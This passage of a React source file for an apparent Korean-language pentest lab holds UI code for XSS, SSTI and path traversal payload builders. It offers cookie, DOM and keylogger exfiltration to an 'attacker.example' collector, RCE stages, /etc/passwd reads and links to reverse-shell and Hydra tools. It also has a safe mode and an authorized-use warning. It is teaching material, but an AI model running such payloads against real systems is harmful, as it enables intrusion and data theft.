    [context, goal, encoding, collectorUrl, redirectUrl],
  );

  return (
    <div className="space-y-4">
      <div className="text-xs text-muted-foreground border border-border bg-black/30 p-3">
        <strong className="text-primary">학습용</strong>: 컨텍스트(HTML/속성/JS/URL/SVG) × 목표(알림/쿠키/DOM/리다이렉트/키로거) × 인코딩 조합으로 변형을 자동 생성합니다.
      </div>
      <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
        <Field label="컨텍스트">
          <select className={inputCls} value={context} onChange={(e) => setContext(e.target.value as XssContext)}>
            <option value="html">HTML 본문</option>
            <option value="attr">속성값 (속성 break-out)</option>
            <option value="js">JavaScript 문자열</option>
            <option value="url">URL / href</option>
            <option value="svg">SVG</option>
          </select>
        </Field>
        <Field label="페이로드 목표">
          <select className={inputCls} value={goal} onChange={(e) => setGoal(e.target.value as XssGoal)}>
            <option value="alert">alert (탐지)</option>
            <option value="exfilCookie">쿠키 외부 전송</option>
            <option value="exfilDom">DOM 전체 외부 전송</option>
            <option value="redirect">리다이렉트</option>
            <option value="keylogger">키로거</option>
          </select>
        </Field>
        <Field label="인코딩">
          <select className={inputCls} value={encoding} onChange={(e) => setEncoding(e.target.value as XssEncoding)}>
            <option value="none">없음</option>
            <option value="html-entity">HTML 엔티티 (&amp;#xxx;)</option>
            <option value="url">URL 인코딩 (%xx)</option>
            <option value="double-url">이중 URL 인코딩</option>
            <option value="unicode">유니코드 (\\uXXXX)</option>
          </select>
        </Field>
      </div>

      {(goal === "exfilCookie" || goal === "exfilDom" || goal === "keylogger") && (
        <Field label="콜렉터 URL (외부 전송 대상)">
          <input className={inputCls} value={collectorUrl} onChange={(e) => setCollectorUrl(e.target.value)} placeholder="https://attacker.example/log" />
        </Field>
      )}
      {goal === "redirect" && (
        <Field label="리다이렉트 대상">
          <input className={inputCls} value={redirectUrl} onChange={(e) => setRedirectUrl(e.target.value)} placeholder="https://attacker.example/phish" />
        </Field>
      )}

      <div className="space-y-3">
        {variants.map((v, i) => (
          <div key={i}>
            <div className="flex items-center justify-between mb-1">
              <div className="text-xs text-primary uppercase tracking-wider">{v.label}</div>
              {v.risky && <span className="text-[10px] text-amber-400 border border-amber-500/40 px-1.5 py-0.5">위험</span>}
            </div>
            <RiskyGate risky={v.risky} safe={safe} reveal={reveal}>
              <CopyableCmd cmd={v.payload} />
            </RiskyGate>
            {v.note && <div className="text-[10px] text-muted-foreground mt-1">⚠ {v.note}</div>}
          </div>
        ))}
      </div>
    </div>
  );
}

// ──────────────────────────────────────────────
// SSTI Builder
// ──────────────────────────────────────────────
function SstiBuilder({ safe, reveal }: { safe: boolean; reveal: boolean }) {
  const [engine, setEngine] = useState<SstiEngine>("jinja2");
  const [stage, setStage] = useState<SstiStage>("detect");
  const [cmd, setCmd] = useState("id");
  const [file, setFile] = useState("/etc/passwd");
  const variants = useMemo(() => buildSsti(engine, stage, cmd, file), [engine, stage, cmd, file]);

  return (
    <div className="space-y-4">
      <div className="text-xs text-muted-foreground border border-border bg-black/30 p-3">
        <strong className="text-primary">SSTI</strong>: 사용자 입력이 템플릿 엔진으로 전달될 때 발생. 산술식(7*7) 평가 → 49 반환 시 의심.
      </div>
      <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
        <Field label="템플릿 엔진">
          <select className={inputCls} value={engine} onChange={(e) => setEngine(e.target.value as SstiEngine)}>
            <option value="jinja2">Jinja2 / Python</option>
            <option value="twig">Twig / PHP (Symfony)</option>
            <option value="freemarker">Freemarker / Java</option>
            <option value="erb">ERB / Ruby</option>
            <option value="velocity">Velocity / Java</option>
            <option value="thymeleaf">Thymeleaf / Java</option>
          </select>
        </Field>
        <Field label="단계">
          <select className={inputCls} value={stage} onChange={(e) => setStage(e.target.value as SstiStage)}>
            <option value="detect">탐지 (수학식)</option>
            <option value="info">정보 노출 (config/env)</option>
            <option value="rce">원격 명령 실행 (RCE)</option>
            <option value="fileRead">파일 읽기</option>
          </select>
        </Field>
        {stage === "rce" && (
          <Field label="실행할 명령">
            <input className={inputCls} value={cmd} onChange={(e) => setCmd(e.target.value)} placeholder="id" />
          </Field>
        )}
        {stage === "fileRead" && (
          <Field label="읽을 파일 경로">
            <input className={inputCls} value={file} onChange={(e) => setFile(e.target.value)} placeholder="/etc/passwd" />
          </Field>
        )}
      </div>

      <div className="space-y-3">
        {variants.length === 0 && (
          <div className="text-xs text-muted-foreground italic">선택한 엔진/단계 조합에 등록된 페이로드가 없습니다.</div>
        )}
        {variants.map((v, i) => (
          <div key={i}>
            <div className="flex items-center justify-between mb-1">
              <div className="text-xs text-primary uppercase tracking-wider">{v.label}</div>
              {v.risky && <span className="text-[10px] text-amber-400 border border-amber-500/40 px-1.5 py-0.5">위험</span>}
            </div>
            <RiskyGate risky={v.risky} safe={safe} reveal={reveal}>
              <CopyableCmd cmd={v.payload} />
            </RiskyGate>
            {v.note && <div className="text-[10px] text-muted-foreground mt-1">⚠ {v.note}</div>}
          </div>
        ))}
      </div>
    </div>
  );
}

// ──────────────────────────────────────────────
// Path Traversal Builder
// ──────────────────────────────────────────────
function TraversalBuilder({ safe, reveal }: { safe: boolean; reveal: boolean }) {
  const [target, setTarget] = useState("etc/passwd");
  const [depth, setDepth] = useState(6);
  const [encoding, setEncoding] = useState<TravEncoding>("none");
  const [bypass, setBypass] = useState<TravBypass>("none");
  const [os, setOs] = useState<"linux" | "windows">("linux");
  const variants = useMemo(
    () => buildTraversal({ target, depth, encoding, bypass, os }),
    [target, depth, encoding, bypass, os],
  );

  return (
    <div className="space-y-4">
      <div className="text-xs text-muted-foreground border border-border bg-black/30 p-3">
        <strong className="text-primary">Path Traversal</strong>: 파일 다운로드/포함 파라미터 (?file=, ?page=, ?template=) 에 ../ 시퀀스를 삽입하여 의도하지 않은 파일에 접근.
      </div>
      <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
        <Field label="대상 OS">
          <select className={inputCls} value={os} onChange={(e) => setOs(e.target.value as "linux" | "windows")}>
            <option value="linux">Linux/Unix</option>
            <option value="windows">Windows</option>
          </select>
        </Field>
        <Field label="대상 파일 경로">
          <input className={inputCls} value={target} onChange={(e) => setTarget(e.target.value)} placeholder={os === "windows" ? "windows\\win.ini" : "etc/passwd"} />
        </Field>
        <Field label={`깊이 (../ 반복: ${depth})`}>
          <input type="range" min={1} max={12} value={depth} onChange={(e) => setDepth(Number(e.target.value))} className="w-full" />
        </Field>
        <Field label="인코딩">
          <select className={inputCls} value={encoding} onChange={(e) => setEncoding(e.target.value as TravEncoding)}>
            <option value="none">없음</option>
            <option value="url">URL (%2e%2e%2f)</option>
            <option value="double-url">이중 URL (%252e...)</option>
            <option value="unicode">유니코드 overlong (..%c0%af)</option>
            <option value="utf8-overlong">UTF-8 overlong</option>
            <option value="back-slash">백슬래시</option>
          </select>
        </Field>
        <Field label="우회 기법">
          <select className={inputCls} value={bypass} onChange={(e) => setBypass(e.target.value as TravBypass)}>
            <option value="none">없음</option>
            <option value="null-byte">널바이트 (%00.png)</option>
            <option value="dot-truncate">점 truncation (구버전 PHP)</option>
            <option value="absolute">절대경로</option>
            <option value="wrapper">PHP wrapper (base64)</option>
          </select>
        </Field>
      </div>

      <div className="space-y-3">
        {variants.map((v, i) => (
          <div key={i}>
            <div className="text-xs text-primary uppercase tracking-wider mb-1">{v.label}</div>
            <RiskyGate risky={true} safe={safe} reveal={reveal}>
              <CopyableCmd cmd={v.payload} />
            </RiskyGate>
            {v.note && <div className="text-[10px] text-muted-foreground mt-1">⚠ {v.note}</div>}
          </div>
        ))}
      </div>
    </div>
  );
}

// ──────────────────────────────────────────────
// Scenarios Catalog
// ──────────────────────────────────────────────
function ScenariosCatalog({ onJump }: { onJump: (id: LabTool) => void }) {
  const [openId, setOpenId] = useState<string | null>(SCENARIOS[0]?.id ?? null);
  const [filterCat, setFilterCat] = useState<string>("all");

  const filtered = filterCat === "all" ? SCENARIOS : SCENARIOS.filter((s) => s.category === filterCat);

  return (
    <div className="space-y-4">
      <div className="text-xs text-muted-foreground border border-border bg-black/30 p-3">
        <strong className="text-primary">학습용 시나리오</strong>: MITRE ATT&amp;CK 전술/기법 매핑과 함께 단계별 진행을 안내합니다. 각 단계의 [도구로 점프] 버튼으로 해당 빌더로 바로 이동할 수 있습니다.
      </div>

      <div className="flex flex-wrap gap-2">
        {(["all", "web", "network", "ad", "cloud", "ir"] as const).map((c) => (
          <button
            key={c}
            onClick={() => setFilterCat(c)}
            className={`px-3 py-1 text-xs uppercase tracking-wider border transition-all ${
              filterCat === c
                ? "bg-primary/20 border-primary text-primary"
                : "border-border text-muted-foreground hover:border-primary hover:text-primary"
            }`}
          >
            {c === "all" ? "전체" : CATEGORY_LABEL[c as keyof typeof CATEGORY_LABEL] ?? c}
          </button>
        ))}
      </div>

      <div className="space-y-3">
        {filtered.map((s) => (
          <ScenarioCard
            key={s.id}
            scenario={s}
            open={openId === s.id}
            onToggle={() => setOpenId(openId === s.id ? null : s.id)}
            onJump={onJump}
          />
        ))}
      </div>
    </div>
  );
}

function ScenarioCard({
  scenario, open, onToggle, onJump,
}: {
  scenario: Scenario; open: boolean; onToggle: () => void; onJump: (id: LabTool) => void;
}) {
  const risk = RISK_LABEL[scenario.risk];
  return (
    <div className="border border-border bg-black/30">
      <button
        onClick={onToggle}
        className="w-full text-left p-4 hover:bg-black/40 transition-colors"
      >
        <div className="flex items-start gap-3">
          <div className="text-xs uppercase tracking-wider text-muted-foreground w-32 shrink-0">
            {CATEGORY_LABEL[scenario.category]}
          </div>
          <div className="flex-1">
            <div className="flex items-center gap-2 flex-wrap">
              <h3 className="text-base font-bold text-primary uppercase">{scenario.title}</h3>
              <span className={`text-[10px] px-1.5 py-0.5 border ${risk.color}`}>위험: {risk.label}</span>
              {scenario.tactics.map((t) => (
                <span key={t} className="text-[10px] px-1.5 py-0.5 border border-border text-muted-foreground">{t}</span>
              ))}
            </div>
            <div className="text-xs text-muted-foreground mt-1">{scenario.summary}</div>
          </div>
          <div className="text-primary text-lg shrink-0">{open ? "−" : "+"}</div>
        </div>
      </button>

      {open && (
        <div className="border-t border-border p-4 space-y-4">
          <div className="text-xs border border-amber-500/30 bg-amber-500/5 p-3 text-amber-200">
            <div className="flex items-start gap-2">
              <AlertTriangle className="w-3 h-3 mt-0.5 shrink-0" />
              <div><strong>전제 조건:</strong> {scenario.prereq}</div>
            </div>
          </div>

          <div className="space-y-3">
            {scenario.steps.map((step, i) => (
              <div key={i} className="border border-border/60 p-3 bg-black/20">
                <div className="flex items-center justify-between gap-2 mb-1 flex-wrap">
                  <div className="text-sm font-bold text-primary">{step.title}</div>
                  <div className="flex items-center gap-2">
                    <span className="text-[10px] text-muted-foreground border border-border px-1.5 py-0.5">{step.tactic}</span>
                    {step.technique?.map((t) => (
                      <span key={t} className="text-[10px] text-cyan-400/80 border border-cyan-500/30 px-1.5 py-0.5">{t}</span>
                    ))}
                  </div>
                </div>
                <div className="text-xs text-muted-foreground whitespace-pre-wrap mb-2">{step.body}</div>
                {step.toolJump && (
                  <button
                    onClick={() => step.toolJump && onJump(step.toolJump)}
                    className="text-[10px] uppercase tracking-wider text-primary border border-primary/40 px-2 py-1 hover:bg-primary/10"
                  >
                    → {TOOL_LIST.find((t) => t.id === step.toolJump)?.label}
                  </button>
                )}
                {step.commands && step.commands.length > 0 && (
                  <div className="mt-2">
                    <CopyableCmd cmd={step.commands.join("\n")} />
                  </div>
                )}
              </div>
            ))}
          </div>

          {scenario.detection && scenario.detection.length > 0 && (
            <div className="border-t border-border pt-3">
              <div className="text-xs font-bold text-emerald-400 uppercase tracking-wider mb-2">탐지 / Blue-team 노트</div>
              <ul className="text-xs text-muted-foreground space-y-1">
                {scenario.detection.map((d, i) => (
                  <li key={i}>• {d}</li>
                ))}
              </ul>
            </div>
          )}

          {scenario.references && scenario.references.length > 0 && (
            <div className="border-t border-border pt-3">
              <div className="text-xs font-bold text-primary uppercase tracking-wider mb-2">참고</div>
              <ul className="text-xs space-y-1">
                {scenario.references.map((r) => (
                  <li key={r.url}>
                    <a href={r.url} target="_blank" rel="noopener noreferrer" className="text-cyan-400 hover:underline">{r.label} ↗</a>
                  </li>
                ))}
              </ul>
            </div>
          )}
        </div>
      )}
    </div>
  );
}

// ──────────────────────────────────────────────
// Page
// ──────────────────────────────────────────────
export default function LabPage() {
  const [active, setActive] = useState<LabTool>("scenarios");
  const { safe, setSafe, reveal, setReveal } = useSafeMode();

  // Group sidebar items
  const groups = useMemo(() => {
    const map = new Map<string, typeof TOOL_LIST>();
    for (const t of TOOL_LIST) {
      const g = t.group ?? "기타";
      const arr = map.get(g) ?? [];
      arr.push(t);
      map.set(g, arr);
    }
    return Array.from(map.entries());
  }, []);

  return (
    <div className="flex h-full">
      <aside className="w-64 border-r border-border bg-background/60 overflow-y-auto p-2 space-y-3">
        <div className="text-[9px] font-bold text-muted-foreground/50 uppercase px-3 py-2 tracking-widest">Pentest Lab</div>

        {/* Safe-mode controls */}
        <div className="px-2 space-y-1.5 pb-2 border-b border-border">
          <button
            onClick={() => setSafe(!safe)}
            className={`w-full flex items-center justify-between gap-2 px-2 py-1.5 text-[11px] border transition-all ${
              safe
                ? "border-emerald-500/40 text-emerald-400 bg-emerald-500/5"
                : "border-amber-500/40 text-amber-400 bg-amber-500/5"
            }`}
            title="안전 모드: 위험 페이로드를 가립니다"
          >
            <span className="flex items-center gap-1.5">
              {safe ? <ShieldCheck className="w-3.5 h-3.5" /> : <ShieldAlert className="w-3.5 h-3.5" />}
              안전 모드
            </span>
            <span className="text-[9px] uppercase">{safe ? "ON" : "OFF"}</span>
          </button>
          {safe && (
            <button
              onClick={() => setReveal(!reveal)}
              className={`w-full flex items-center justify-between gap-2 px-2 py-1.5 text-[11px] border ${
                reveal ? "border-amber-500/40 text-amber-400" : "border-border text-muted-foreground"
              }`}
              title="위험 페이로드 표시 (모자이크 해제)"
            >
              <span className="flex items-center gap-1.5">
                {reveal ? <Eye className="w-3.5 h-3.5" /> : <EyeOff className="w-3.5 h-3.5" />}
                위험 표시
              </span>
              <span className="text-[9px] uppercase">{reveal ? "ON" : "OFF"}</span>
            </button>
          )}
          <div className="text-[9px] text-muted-foreground/70 px-1 leading-snug">
            ※ 안전 모드는 실수 방지/경고용 UX이며 보안 격리 수단이 아닙니다.
          </div>
        </div>

        {groups.map(([gname, items]) => (
          <div key={gname} className="space-y-0.5">
            <div className="text-[9px] font-bold text-muted-foreground/50 uppercase px-3 py-1 tracking-widest">— {gname} —</div>
            {items.map((t) => (
              <button
                key={t.id}
                onClick={() => setActive(t.id)}
                className={`w-full flex items-center gap-3 px-3 py-2 text-sm border transition-all ${
                  active === t.id
                    ? "bg-primary/20 border-primary text-primary"
                    : "border-transparent text-muted-foreground hover:border-border hover:text-primary"
                }`}
              >
                {t.icon}
                <span className="text-xs">{t.label}</span>
              </button>
            ))}
          </div>
        ))}

        <div className="border-t border-border mt-3 pt-3 px-3 text-[10px] text-muted-foreground space-y-1">
          <div className="flex items-start gap-1.5">
            <AlertTriangle className="w-3 h-3 text-amber-400 mt-0.5 shrink-0" />
            <span>본인 소유 또는 명시적 허가 받은 대상에만 사용. 모든 명령은 로컬 칼리에서 실행.</span>
          </div>
        </div>
      </aside>

      <div className="flex-1 overflow-y-auto p-6">
        <div className="max-w-4xl mx-auto">
          <h2 className="text-2xl font-bold text-primary uppercase tracking-widest hud-glow mb-2">
            {TOOL_LIST.find((t) => t.id === active)?.label}
          </h2>
          <div className="h-px w-full bg-gradient-to-r from-primary/50 to-transparent mb-6" />
          {active === "scenarios" && <ScenariosCatalog onJump={setActive} />}
          {active === "nmap" && <NmapBuilder />}
          {active === "subdomain" && <SubdomainTool />}
          {active === "sqli" && <SqliBuilder />}
          {active === "xss" && <XssBuilder safe={safe} reveal={reveal} />}
          {active === "ssti" && <SstiBuilder safe={safe} reveal={reveal} />}
          {active === "traversal" && <TraversalBuilder safe={safe} reveal={reveal} />}
          {active === "msf" && <MsfSnippets />}
          {active === "dirbrute" && <DirBruteBuilder />}
          {active === "revshell" && <RevShellGen />}
          {active === "hydra" && <HydraBuilder />}
          {active === "payloads" && <Payloads />}
        </div>
      </div>
    </div>
  );
}
